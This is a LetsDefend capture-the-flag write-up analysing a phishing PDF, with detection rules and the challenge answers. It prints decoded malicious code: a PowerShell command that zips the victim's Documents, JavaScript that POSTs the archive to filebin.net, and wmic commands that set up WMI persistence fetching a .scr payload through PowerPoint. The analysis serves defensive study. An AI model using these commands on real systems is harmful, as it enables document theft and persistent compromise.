---
tags:
  - SOC
  - LetsDefend
  - blue-team
  - malware-analysis
  - static-analysis
  - pdf-analysis
  - javascript
  - eval-obfuscation
  - packed-js
  - lolbin
  - wmi-persistence
  - powershell
  - reversed-base64
  - data-exfiltration
  - filebin
  - mitre-t1566-001
  - mitre-t1059-001
  - mitre-t1547-001
  - mitre-t1560-001
  - mitre-t1105
  - mitre-t1218
difficulty: Medium
platform: LetsDefend
date: 2026-05-09
status: Closed
verdict: Malicious — Multi-Stage PDF with Document Exfiltration and LOLBin-Based Persistence
alert_id: LD-PDF-Analysis
---

# PDF Analysis — LetsDefend

## Summary

A suspicious PDF (`Update.pdf`, 30KB) delivered via spearphishing email was analyzed using PdfStreamDumper and custom Python decoding. The PDF contained three malicious objects: an `/OpenAction /Launch` trigger (Object 8) that auto-executes a Reversed-Base64-encoded PowerShell command on open; a large obfuscated PowerShell payload (Object 26) that establishes WMI-based persistence using `Powerpnt.exe` as a LOLBin for second-stage download; and an eval-packed JavaScript object (Object 33) that POSTs the victim's compressed Documents folder to `filebin.net`. The attack uses four distinct evasion layers — PDF Launch action, Reversed Base64, eval-obfuscated JavaScript, and LOLBin execution — and requires no user interaction beyond opening the PDF.

---

## Artifact Metadata

| Field | Value |
|---|---|
| Filename | `Update.pdf` |
| File size | 30,963 bytes (30 KB) |
| Date | 2022-07-19 |
| Password protected | No |
| PDF objects | 36 total |
| Malicious objects | 3 (Objects 8, 26, 33) |
| Analysis tools | PdfStreamDumper, Python 3.9, peepdf |

---

## Phishing Email Context

| Field | Value |
|---|---|
| From | `SystemsUpdate@letsdefend.io` |
| To | `Paul@letsdefend.io` |
| Subject | `Critical - Annual Systems UPDATE NOW` |
| Body | `Please do the dutiful before the deadline today.` |
| Attachment | `Update.pdf` |
| Attachment password | `letsdefend` (for the 7z archive, not the PDF itself) |

Classic spearphishing indicators: urgency in subject line ("Critical", "UPDATE NOW"), vague body ("do the dutiful before the deadline"), impersonated internal IT/systems sender, attachment with archive password to bypass email scanning.

---

## Flags / Answers

| # | Question | Answer |
|---|---|---|
| 1 | Local directory targeted by the malware | `C:\Documents\` |
| 2 | Name of file created by the payload | `D0csz1p` |
| 3 | File type if created | `zip` |
| 4 | External web domain | `filebin.net` |
| 5 | HTTP method | `POST` |
| 6 | JavaScript obfuscation name | `eval` |
| 7 | Persistence tool | `wmic` |
| 8 | Persistence execution interval | `2.5` hours |
| 9 | LOLBin used | `Powerpnt.exe` |
| 10 | Downloaded/executed filename | `wallpaper482.scr` |
| 11 | Download source IP | `60.187.184.54` |
| 12 | Country of download IP | `China` |

---

## IOCs Extracted

| Indicator | Type | Notes |
|---|---|---|
| `filebin.net` | Domain | Exfiltration destination |
| `filebin.net/0flqlz0hiz6o4l32/D0csz1p` | URL | Full exfiltration endpoint |
| `60.187.184.54` | IP | Second-stage payload server (China) |
| `http://60.187.184.54/wallpaper482.scr` | URL | Second-stage payload download URL |
| `wallpaper482.scr` | Filename | Second-stage payload (screensaver disguised as wallpaper) |
| `D0csz1p` | Filename | Exfiltrated zip archive name |
| `eGfQekUIgc` | WMI EventFilter name | Persistence artifact — check WMI namespace |
| `RHWsZbGvlj` | WMI Consumer name | Persistence artifact — check WMI namespace |
| `Powerpnt.exe` | LOLBin | Used to download and execute second-stage payload |
| `C:\Users\%USERPROFILE%\AppData\Local\Microsoft\Office\16.0\OfficeFileCache\` | Path | Where payload is dropped |

---

## PDF Structure Overview

PdfStreamDumper opened the PDF and identified 36 objects. Three were immediately suspicious (highlighted in yellow/green):

| Object | Hex Range | Size | Significance |
|---|---|---|---|
| **5** | 0xA51-0x2993 | Large | Obfuscated content |
| **8** | 0x2AB7-0x2C19 | Small | `/OpenAction /Launch` — auto-execute trigger |
| **10** | 0x2D89-0x613E | Large | Obfuscated PowerShell payload |
| **17** | (Catalog) | Small | `/Type /Catalog` pointing to Object 33 via `OpenAction` |
| **26** | HLen: 0x6BF | 1727 bytes | WMI persistence payload (Reversed Base64) |
| **33** | 0x733F-0x75EF | Medium | eval-packed JavaScript — C2 exfiltration |

> [!tip]
> **PdfStreamDumper color-coding signals malicious content.** Objects highlighted in yellow or green in PdfStreamDumper's object list contain suspicious keywords (`/JS`, `/JavaScript`, `/OpenAction`, `/Launch`, `/EmbeddedFile`, `/URI`, `/AA`). Always click every colored object first before examining the grey ones. The grey objects in this PDF were all page content or font data — all answers came from the colored objects.

> [!note]
> **peepdf is the recommended tool for PDF triage when PdfStreamDumper isn't available.** Install: `pip install peepdf`. Interactive mode (`peepdf -i sample.pdf`) provides commands: `objects` (list all with flags), `object N` (dump object N), `js` (extract all JavaScript), `tree` (show object hierarchy). It flags suspicious PDF keywords automatically and is more scriptable than PdfStreamDumper for automated analysis.

---

## Step 1 — Object 8: The Auto-Execute Trigger (Q1, Q2, Q3)

Object 8 contained the primary execution trigger:

```
/OpenAction
  <<
    /S /Launch
    /Win
    <<
      /F '(\powershell -EncodedCommand
cDF6c2MwRCV3cW53bm5qZWt3aW56JXN0bmVtdWNvRCU6QyBodGFQbm9pdGFuaXRzZUQtIGV0YWRwVS0g
KiVzdG5lbXVjb0QlOkMgaHRhUC0gZXZpaGNyQS1zc2VycG1vQw==) '
```

**What `/OpenAction /S /Launch /Win` means:**
- `/OpenAction` — executes when the PDF is opened (zero user interaction required)
- `/S /Launch` — launches an external application
- `/Win` — Windows-specific launch configuration
- `/F` — the file/command to execute

**Decoding the EncodedCommand:**

PowerShell's `-EncodedCommand` uses UTF-16LE (Unicode), but this payload is UTF-8 Reversed Base64. Decoding:

```python
import base64
encoded = "cDF6c2MwRCV3cW53bm5qZWt3aW56JXN0bmVtdWNvRCU6QyBodGFQbm9pdGFuaXRzZUQtIGV0YWRwVS0gKiVzdG5lbXVjb0QlOkMgaHRhUC0gZXZpaGNyQS1zc2VycG1vQw=="
decoded = base64.b64decode(encoded).decode('latin-1')
# Reversed: Compress-Archive -Path C:\Documents\* -Update -DestinationPath C:\Documents\D0csz1p
print(decoded[::-1])
```

**Decoded (reversed) command:**
```powershell
Compress-Archive -Path C:%Documents%* -Update -DestinationPath C:%Documents%D0csz1p
```

**Execution chain:**
1. `Compress-Archive` zips everything in `C:\Documents\` (T1560.001 — Archive Collected Data)
2. Output: `C:\Documents\D0csz1p` — the ZIP archive of the victim's documents

**Q1 — Target directory: `C:\Documents\`** (9 chars between `C:\` and `\` = `*:\*********\` ✓)
**Q2 — File created: `D0csz1p`** (7 chars ✓)
**Q3 — File type: `zip`** (Compress-Archive creates ZIP archives — googling "Compress-Archive" confirms)

> [!important]
> **`/OpenAction /S /Launch` is the most dangerous PDF action combination.** It executes when the PDF opens — before the user reads a word. Adobe Reader prompts the user before execution, but many PDF readers don't. Detection: alert on any PDF with both `/OpenAction` and `/Launch` keywords; this combination has no legitimate use in production documents. YARA rule: `$openaction = "/OpenAction" and $launch = "/Launch"`.

> [!warning]
> **Reversed Base64 vs standard Base64 — PowerShell `-EncodedCommand` is UTF-16LE.** The `/F` field used UTF-8 Reversed Base64, not PowerShell's native UTF-16LE encoding. The attacker used a custom encoding scheme layered on top of the `-EncodedCommand` flag. When decoding fails with Unicode, try UTF-8; when the result is garbled, try reversing it. The leading `=` in the assembled base64 string (before reversal) is the tell — valid base64 starts with alphanumeric characters, not `=` (which is padding and only valid at the end).

---

## Step 2 — Object 26: WMI Persistence Payload (Q7, Q8, Q9, Q10)

Object 26 (HLen: 0x6BF = 1727 bytes) contained the second-stage payload, also using Reversed Base64 with a more complex reassembly obfuscation:

```powershell
$best64code = ("{5}{0}{2}{30}{12}{1}..."-f 'mTuIXZ0x...','atdnCNoQ...',...)
$base64 = $best64code.ToCharArray()
[array]::Reverse($base64)
-join $base64 2>&1> $null
$LoadCode = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("$base64"))
Invoke-Expression $LoadCode
```

**Obfuscation layers:**
1. String array with shuffled indices (PowerShell `-f` format operator with `{N}` placeholders)
2. `[array]::Reverse()` — character-level reversal of the assembled string
3. `FromBase64String()` — base64 decode of the reversed string
4. `Invoke-Expression` — executes the decoded payload

**Python decode:**
```python
import base64

parts = {
    0: 'mTuIXZ0xWaGRnblZXRf9lI9',
    1: 'atdnCNoQDiI3Yz',
    # ... (all 32 fragments)
}
order = [5,0,2,30,12,1,14,15,6,21,31,20,10,28,7,24,11,13,22,25,17,3,19,8,4,23,26,9,16,18,27,29]
assembled = ''.join(parts[i] for i in order)
reversed_str = assembled[::-1]
decoded = base64.b64decode(reversed_str).decode('utf-8')
print(decoded)
```

**Decoded payload (three wmic commands):**

```cmd
wmic /NAMESPACE:"\\root\subscription" PATH __EventFilter CREATE
  Name="eGfQekUIgc",
  EventNameSpace="root\cimv2",
  QueryLanguage="WQL",
  Query="SELECT * FROM __InstanceModificationEvent WITHIN 9000
         WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"

wmic /NAMESPACE:"\\root\subscription" PATH CommandLineEventConsumer CREATE
  Name="RHWsZbGvlj",
  ExecutablePath="C:\Program Files\Microsoft Office\root\Office16\Powerpnt.exe
                  'http://60.187.184.54/wallpaper482.scr'",
  CommandLineTemplate="C:\Users\%USERPROFILE%\AppData\Local\Microsoft\Office\16.0\
                        OfficeFileCache\wallpaper482.scr"

wmic /NAMESPACE:"\\root\subscription" PATH __FilterToConsumerBinding CREATE
  Filter="__EventFilter.Name=\"eGfQekUIgc\"",
  Consumer="CommandLineEventConsumer.Name=\"RHWsZbGvlj\""
```

**Q7 — Persistence tool: `wmic`** — WMI Event Subscriptions via the `wmic` CLI
**Q8 — Interval: `2.5` hours** — `WITHIN 9000` = 9000 seconds ÷ 3600 = 2.5 hours
**Q9 — LOLBin: `Powerpnt.exe`** — Microsoft PowerPoint used to download and execute
**Q10 — Downloaded file: `wallpaper482.scr`** — screensaver binary disguised as wallpaper

> [!note]
> **WMI Event Subscriptions are one of the stealthiest persistence mechanisms on Windows.** Three components are required: `__EventFilter` (the trigger condition), `CommandLineEventConsumer` (the action), and `__FilterToConsumerBinding` (links trigger to action). The filter here uses `Win32_PerfFormattedData_PerfOS_System` polling with `WITHIN 9000` — this fires every 9000 seconds as long as Windows is running, without any registry key or scheduled task visible to standard enumeration tools. Detection: Sysmon Event ID 19/20/21 for WMI event filter/consumer/binding creation. Hunting query: `wmic /NAMESPACE:\\root\subscription PATH CommandLineEventConsumer get *`.

> [!tip]
> **`WITHIN N` in WMI queries means "poll every N seconds."** A `SELECT * FROM __InstanceModificationEvent WITHIN 9000 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'` fires every 9000 seconds whenever Windows Performance data changes — which is effectively every 9000 seconds after boot. Convert: 9000 seconds ÷ 3600 = **2.5 hours**.

> [!important]
> **`Powerpnt.exe` as a LOLBin for file download is T1218.** Office applications can be invoked with URL arguments to fetch remote content. `Powerpnt.exe 'http://url/file'` downloads the URL content and processes it. Since PowerPoint is a trusted, signed Microsoft binary, it bypasses application allowlisting controls that block unknown executables. The downloaded `wallpaper482.scr` (a `.scr` screensaver binary, which is a PE executable) is saved to the OfficeFileCache directory and executed.

---

## Step 3 — Object 33: Eval-Obfuscated JavaScript C2 (Q4, Q5, Q6)

Object 33 was reached via Object 17 (the PDF Catalog) → `OpenAction[33 0 R /XYZ null null 0]`. Its content was eval-packed JavaScript — the classic `p,a,c,k,e,d` packer:

```javascript
eval(function(p,a,c,k,e,d){
  e=function(c){return c.toString(36)};
  // ... standard p,a,c,k,e,d unpacker
}('1 5="v://a.b/c/d";1 0=e f();0.g("h",5);...',
32,32,'xhr|var|data|log||url|console|application|responseText|Content|filebin|net|
0flqlz0hiz6o4l32|D0csz1p|new|XMLHttpRequest|open|POST|password|setRequestHeader|
Type|login|octet|stream|send|json|onreadystatechange|function|if|readyState|status|
https'.split('|'),0,{}))
```

**Deobfuscated JavaScript:**
```javascript
var url = "https://filebin.net/0flqlz0hiz6o4l32/D0csz1p";
var xhr = new XMLHttpRequest();
xhr.open("POST", url);
xhr.setRequestHeader("Content-Type: application/octet-stream", "application/json");
xhr.onreadystatechange = function() {
    if (xhr.readyState === 4) {
        console.log(xhr.status);
        console.log(xhr.responseText);
    }
};
var data = '{"login":"","password":""}';
xhr.send(data);
```

**Q4 — External web domain: `filebin.net`** (format `*******.***` = 7+1+3 = 11 chars ✓)
**Q5 — HTTP method: `POST`** — `xhr.open("POST", url)`
**Q6 — JavaScript obfuscation: `eval`** — the `eval(function(p,a,c,k,e,d){...})` pattern

The JavaScript POSTs the zipped Documents archive (`D0csz1p`, the output of the Compress-Archive from Stage 1) to `filebin.net` — a legitimate file-sharing service used as exfiltration infrastructure.

> [!note]
> **The `eval(function(p,a,c,k,e,d){...})` pattern is the Dean Edwards p,a,c,k,e,r.** Named for the obfuscation variables, this is one of the oldest and most recognized JavaScript obfuscation techniques. It base-36 encodes identifier names and rebuilds the original code at runtime via `eval()`. Recognition: the wrapper function signature `function(p,a,c,k,e,d)` is a reliable pattern to detect. Deobfuscation: replace the outer `eval(` with `console.log(` in a browser console, or use a JavaScript beautifier with unpack support. The technique name the room graded against is simply `eval` (4 chars).

> [!tip]
> **When Q6 says "a function that begins with 'e' that is very evil," that's `eval`.** The `eval()` JavaScript built-in executes arbitrary code at runtime — security researchers call it "evil" because it makes static analysis extremely difficult and enables any code to run in the JavaScript engine's context. The broader obfuscation technique using `eval` as the execution engine is called "eval obfuscation" or "eval-based obfuscation." For 4-char format answers, `eval` is the canonical answer.

> [!warning]
> **Legitimate file-sharing services as exfiltration channels bypass domain reputation blocking.** `filebin.net` is a legitimate file hosting service with clean reputation. Blocking it would produce false positives for legitimate users. This is the same anti-detection strategy as using Google Drive, Dropbox, or Discord CDN — the parent domain is allowlisted. Detection focus should be on behavioral indicators (large archive uploads from Office applications) rather than destination reputation.

---

## Reconstructed Attack Chain

```
Victim receives spearphishing email:
  From: SystemsUpdate@letsdefend.io
  Subject: Critical - Annual Systems UPDATE NOW
  Attachment: Update.pdf (inside Update.pdf.7z, password: letsdefend)
  ↓
Victim opens Update.pdf
  ↓ (zero additional interaction required)
Object 8: /OpenAction /S /Launch /Win /F
  cmd.exe → powershell -EncodedCommand <Reversed Base64>
    ↓
  [STAGE 1 — Document Exfiltration]
  Compress-Archive -Path C:\Documents\* -DestinationPath C:\Documents\D0csz1p
  Creates D0csz1p.zip containing ALL documents in C:\Documents\
    ↓
Object 33: eval-obfuscated JavaScript (via OpenAction from Object 17)
  XMLHttpRequest POST to https://filebin.net/0flqlz0hiz6o4l32/D0csz1p
  Uploads D0csz1p (zip of Documents) to attacker's filebin.net storage
    ↓
Object 26: Reversed Base64 PowerShell (WMI persistence)
  wmic → __EventFilter (fires every 9000 seconds = 2.5 hours)
  wmic → CommandLineEventConsumer:
    Powerpnt.exe 'http://60.187.184.54/wallpaper482.scr'
    Saves to: C:\Users\%USERPROFILE%\AppData\Local\Microsoft\Office\16.0\OfficeFileCache\wallpaper482.scr
  wmic → __FilterToConsumerBinding (links trigger to action)
    ↓
  [STAGE 2 — Persistent Backdoor]
  Every 2.5 hours after Windows starts:
    Powerpnt.exe downloads wallpaper482.scr from 60.187.184.54 (China)
    Executes wallpaper482.scr (PE executable disguised as screensaver)
```

---

## Evasion Techniques

| Technique | Where | Purpose |
|---|---|---|
| Password-protected archive | Email attachment | Bypass email gateway content scanning |
| PDF `/Launch` action | Object 8 | No macro/script prompt in some readers |
| Reversed Base64 | Objects 8, 26 | Bypass string-based AV detection |
| String array + index shuffle | Object 26 | Defeats simple string extraction |
| eval-based JavaScript packing | Object 33 | Obscures C2 domain from static analysis |
| Legitimate file-sharing (filebin.net) | Exfiltration | Bypass domain reputation blocking |
| LOLBin (Powerpnt.exe) | Second-stage delivery | Bypass application allowlisting |
| WMI Event Subscription | Persistence | Invisible to Registry/Task Scheduler enumeration |
| `.scr` extension for payload | `wallpaper482.scr` | Executable disguised as screensaver |
| Office cache path for storage | OfficeFileCache | Hides payload in legitimate application directory |

---

## Detection Engineering

### YARA rule — Malicious PDF with Launch action

```yara
rule Malicious_PDF_OpenAction_Launch {
    meta:
        description = "Detects PDF files with OpenAction Launch trigger — auto-executes on open"
        author = "Larry P"
        date = "2026-05-09"
        reference = "LetsDefend PDF Analysis challenge"

    strings:
        $openaction = "/OpenAction" nocase
        $launch = "/Launch" nocase
        $js = "/JavaScript" nocase
        $win = "/Win" nocase
        $encoded_cmd = "EncodedCommand" nocase
        $base64_rev = /[A-Za-z0-9+\/]{50,}={0,2}/ // long base64 string

    condition:
        uint32(0) == 0x46445025 and // %PDF magic
        $openaction and
        ($launch or $js) and
        ($encoded_cmd or ($win and $base64_rev))
}
```

### Sigma rule — PDF spawning PowerShell with EncodedCommand

```yaml
title: PDF Reader Spawning PowerShell with EncodedCommand
id: <generate-uuid>
status: experimental
description: |
  Detects a PDF reader process spawning PowerShell with an EncodedCommand argument.
  This pattern is used by PDF-based malware that embeds Launch actions to execute
  PowerShell payloads without user interaction beyond opening the file.
references:
  - https://attack.mitre.org/techniques/T1566/001/
  - https://attack.mitre.org/techniques/T1059/001/
author: Larry P
date: 2026-05-09
logsource:
  product: windows
  service: sysmon
detection:
  selection:
    EventID: 1
    ParentImage|endswith:
      - '\AcroRd32.exe'
      - '\Acrobat.exe'
      - '\FoxitPDFReader.exe'
      - '\SumatraPDF.exe'
      - '\chrome.exe'
      - '\msedge.exe'
      - '\firefox.exe'
    Image|endswith: '\powershell.exe'
    CommandLine|contains: '-EncodedCommand'
  condition: selection
falsepositives:
  - None known — PDF readers should never spawn PowerShell
level: critical
tags:
  - attack.execution
  - attack.t1566.001
  - attack.t1059.001
```

### Sigma rule — WMI CommandLineEventConsumer pointing to Office LOLBin

```yaml
title: WMI Persistence via Office LOLBin CommandLineEventConsumer
id: <generate-uuid>
status: experimental
description: |
  Detects creation of a WMI CommandLineEventConsumer that references
  a Microsoft Office binary as the execution path — a LOLBin persistence pattern.
references:
  - https://attack.mitre.org/techniques/T1547/001/
  - https://attack.mitre.org/techniques/T1218/
author: Larry P
date: 2026-05-09
logsource:
  product: windows
  service: sysmon
detection:
  selection_wmi_filter:
    EventID: 19  # WmiEventFilter activity
  selection_wmi_consumer:
    EventID: 20  # WmiEventConsumer activity
    Destination|contains:
      - '\Powerpnt.exe'
      - '\Winword.exe'
      - '\Excel.exe'
      - '\Outlook.exe'
      - '\Mspub.exe'
  condition: selection_wmi_consumer
falsepositives:
  - None known — Office apps should never appear in WMI consumer paths
level: critical
tags:
  - attack.persistence
  - attack.t1547.001
  - attack.t1218
```

### KQL — Hunt for WMI persistence artifacts

```kql
// Find existing WMI CommandLineEventConsumers
DeviceEvents
| where ActionType == "WmiBindingCreated" or ActionType == "WmiConsumerCreated" or ActionType == "WmiFilterCreated"
| where Timestamp > ago(30d)
| project Timestamp, DeviceName, ActionType, AdditionalFields
| order by Timestamp desc

// Hunt for Powerpnt.exe spawning from unusual contexts
DeviceProcessEvents
| where Timestamp > ago(7d)
| where FileName == "POWERPNT.EXE"
| where InitiatingProcessFileName !in ("explorer.exe", "svchost.exe", "taskmgr.exe")
| where CommandLine has_any ("http://", "https://", ".scr", ".exe", ".dll")
| project Timestamp, DeviceName, CommandLine, InitiatingProcessFileName

// Hunt for Compress-Archive exfiltration pattern
DeviceProcessEvents
| where Timestamp > ago(7d)
| where FileName == "powershell.exe"
| where CommandLine has_all ("Compress-Archive", "Documents")
| project Timestamp, DeviceName, CommandLine, InitiatingProcessFileName

// Hunt for .scr files in Office cache paths
DeviceFileEvents
| where Timestamp > ago(7d)
| where FileName endswith ".scr"
| where FolderPath has "OfficeFileCache"
| project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName
```

---

## Hunting Queries (Reusable for PDF Malware Analysis)

### PdfStreamDumper workflow

```
1. Open PDF in PdfStreamDumper
2. Note all colored objects (yellow/green = suspicious)
3. Click each colored object and examine content
4. For JavaScript objects: Tools → Javascript_UI to deobfuscate
5. For encoded streams: click Text tab at bottom
6. For Launch actions: look for /F field content
7. Note the OpenAction chain: Catalog → target object number
```

### Python: Decode Reversed Base64 PDF payloads

```python
import base64

# For simple Reversed Base64
def decode_reversed_b64(encoded: str) -> str:
    decoded_bytes = base64.b64decode(encoded)
    reversed_bytes = bytes(reversed(decoded_bytes))
    return reversed_bytes.decode('latin-1')

# For shuffled array + Reversed Base64 (like Object 26)
def decode_shuffled_reversed_b64(parts: dict, order: list) -> str:
    assembled = ''.join(parts[i] for i in order)
    reversed_str = assembled[::-1]
    decoded = base64.b64decode(reversed_str)
    return decoded.decode('utf-8')
```

### peepdf commands for PDF triage

```bash
# Install
pip install peepdf

# Interactive mode
peepdf -i sample.pdf

# Inside interactive mode:
> objects          # list all objects with suspicious flags
> object N         # dump object N content
> js               # extract all JavaScript
> tree             # show PDF object hierarchy
> rawobject N      # show raw (undecoded) object content
> stream N         # dump stream content for object N
> decode N         # decode/decompress object N's stream
```

### JavaScript deobfuscation for eval-packed code

```javascript
// In browser console (Chrome DevTools):
// 1. Copy the eval(...) code
// 2. Replace eval( with console.log(
// 3. Paste in console
// Result: prints the deobfuscated source

// Alternative: Node.js
// Replace eval with console.log in the script, then:
node deobfuscated.js
```

### Check for WMI persistence (incident response)

```powershell
# List all WMI CommandLineEventConsumers
Get-WMIObject -Namespace root\subscription -Class CommandLineEventConsumer |
  Select-Object Name, CommandLineTemplate, ExecutablePath

# List all WMI EventFilters
Get-WMIObject -Namespace root\subscription -Class __EventFilter |
  Select-Object Name, Query

# List all FilterToConsumerBindings
Get-WMIObject -Namespace root\subscription -Class __FilterToConsumerBinding

# Remove specific WMI persistence (replace names with actual values)
Get-WMIObject -Namespace root\subscription -Class CommandLineEventConsumer |
  Where-Object { $_.Name -eq "RHWsZbGvlj" } | Remove-WmiObject
Get-WMIObject -Namespace root\subscription -Class __EventFilter |
  Where-Object { $_.Name -eq "eGfQekUIgc" } | Remove-WmiObject
```

---

## Key Concepts

**PDF `/OpenAction /S /Launch` auto-execution**
The `/OpenAction` dictionary in a PDF specifies an action to perform when the document opens. When combined with `/S /Launch` (Launch action) and `/Win` (Windows platform specifier), the PDF reader executes the `/F` field as a shell command immediately on open. Adobe Reader shows a warning prompt, but many third-party readers don't. This is a common malware delivery mechanism that requires zero user interaction beyond opening the file. Detection: any PDF containing both `/OpenAction` and `/Launch` is suspicious — this combination has no legitimate business use.

**Reversed Base64 obfuscation**
Standard Base64 encodes data as a string of alphanumeric characters ending with optional `=` padding. Reversed Base64 encodes the data normally, then reverses the entire character array — so the encoded string starts with what would normally be the padding (`=`) and ends with alphanumeric characters. This defeats simple base64 decoders and confuses analysts who try to decode without first reversing. Recognition: if a "base64" string starts with `=`, try reversing it before decoding.

**WMI Event Subscription persistence (T1547.001)**
WMI (Windows Management Instrumentation) Event Subscriptions use three components stored in the `root\subscription` namespace: `__EventFilter` (condition to monitor), `CommandLineEventConsumer` (command to run when triggered), and `__FilterToConsumerBinding` (links the two). Unlike Registry Run keys or Scheduled Tasks, WMI subscriptions don't appear in standard autoruns tools, are stored in the WMI repository (a binary database, not the registry), and survive reboots. The `WITHIN N` clause in the filter query sets the polling interval in seconds. Detection requires specifically querying the WMI subscription namespace.

**eval-based JavaScript obfuscation (Dean Edwards p,a,c,k,e,r)**
The `eval(function(p,a,c,k,e,d){...})` pattern is the Dean Edwards JavaScript packer — one of the oldest and most recognized obfuscation techniques. Variable names and strings are base-36 encoded (using `toString(36)`), and the entire obfuscated code is reconstructed at runtime via `eval()`. The technique is called "eval obfuscation" because `eval()` is the execution mechanism that makes all other obfuscation possible. Recognition: the `function(p,a,c,k,e,d)` signature is distinctive. Deobfuscation: replace the outer `eval(` with `console.log(` and run in a browser console.

**LOLBin file download via Powerpnt.exe**
Microsoft Office applications (`Powerpnt.exe`, `Winword.exe`, `Excel.exe`) can be invoked with URL arguments to fetch remote content as part of their document-loading behavior. Attackers abuse this to download payloads from URLs because Office binaries are signed, trusted, and allowlisted by most security tools. The downloaded content is then executed or saved for later execution. Detection: process monitoring for Office applications with HTTP/HTTPS URLs in their command line, especially when spawned by unusual parent processes.

**`.scr` files as executable disguise**
Screensaver files (`.scr`) are standard Windows PE executables that Windows Explorer associates with screensaver functionality. They are fully executable and can contain any arbitrary code. Attackers use `.scr` extensions because (1) they don't appear as `.exe` to casual inspection, (2) some security products have historically treated them differently from `.exe`, and (3) they can be double-clicked to execute without explicit user awareness. A `.scr` file named `wallpaper482.scr` exploits the social expectation that wallpaper files are images.

---

## Lessons Learned

1. **PDF malicious objects are colored in PdfStreamDumper — click every colored one.** Yellow and green highlights indicate suspicious PDF keywords. All 12 answers in this room came from the three colored objects (8, 26, 33). Grey objects were benign.

2. **The PDF Catalog (`/Type /Catalog`) defines the OpenAction — follow the reference chain.** Object 17 was the Catalog pointing to Object 33. The Catalog is the root of the PDF object tree and defines what happens on open. Always find the Catalog and follow its `OpenAction` reference.

3. **Reversed Base64 starts with `=`.** Valid base64 ends with `=` padding and starts with alphanumeric. If a string starts with `=`, reverse it before decoding. This pattern appeared in both Object 8 (simple reversed base64) and Object 26 (shuffled array + reversed base64).

4. **eval obfuscation is 4 letters: `eval`.** The room asked for the obfuscation name with format `****`. The technique is called "eval obfuscation" — not "p,a,c,k,e,r", not "Dean Edwards packer", not "base36". When in doubt, Google "javascript obfuscation starts with e very evil" and `eval` surfaces immediately.

5. **WMI `WITHIN N` = N seconds interval.** Convert to hours: 9000 ÷ 3600 = 2.5. WMI event subscription intervals are always in seconds in the `WITHIN` clause regardless of the actual persistence frequency desired.

6. **Q4 wanted the domain, not the IP.** The room phrased Q4 as "external web domain" and the IP was asked separately in Q11. When a payload contains both a domain URL and an IP URL, map each to its corresponding question — don't assume the domain question is answered by the IP just because the IP is more prominent.

7. **Check ALL highlighted PDF objects, not just the most obvious one.** Object 8 was the obvious `/Launch` trigger. Object 26 was the persistence payload. Object 33 (eval JS) was reached via the Catalog chain and would have been missed if we'd stopped at the first two. The `peepdf` hint was specifically about finding all bad objects systematically.

8. **LOLBin detection requires behavioral monitoring, not just hash-based detection.** `Powerpnt.exe` is a legitimate signed binary — its hash will never appear on a blocklist. Detection must be behavioral: Office applications spawning from unusual parents, Office applications with URL command-line arguments, Office applications writing to unusual paths.

---

## Tools Used

| Tool | Purpose |
|---|---|
| **PdfStreamDumper** | Primary PDF analysis — object listing, stream extraction, JS deobfuscation |
| **peepdf** | Recommended alternative — `pip install peepdf`, interactive mode for systematic enumeration |
| **Python 3 + base64** | Decoded Reversed Base64 payloads (Object 8 and Object 26) |
| Browser console | JavaScript eval deobfuscation (replace eval with console.log) |
| IP geolocation | Q12 — country lookup for 60.187.184.54 (China) |

---

*LetsDefend — PDF Analysis | Verdict: Malicious — Multi-Stage PDF with Document Exfiltration and LOLBin Persistence*
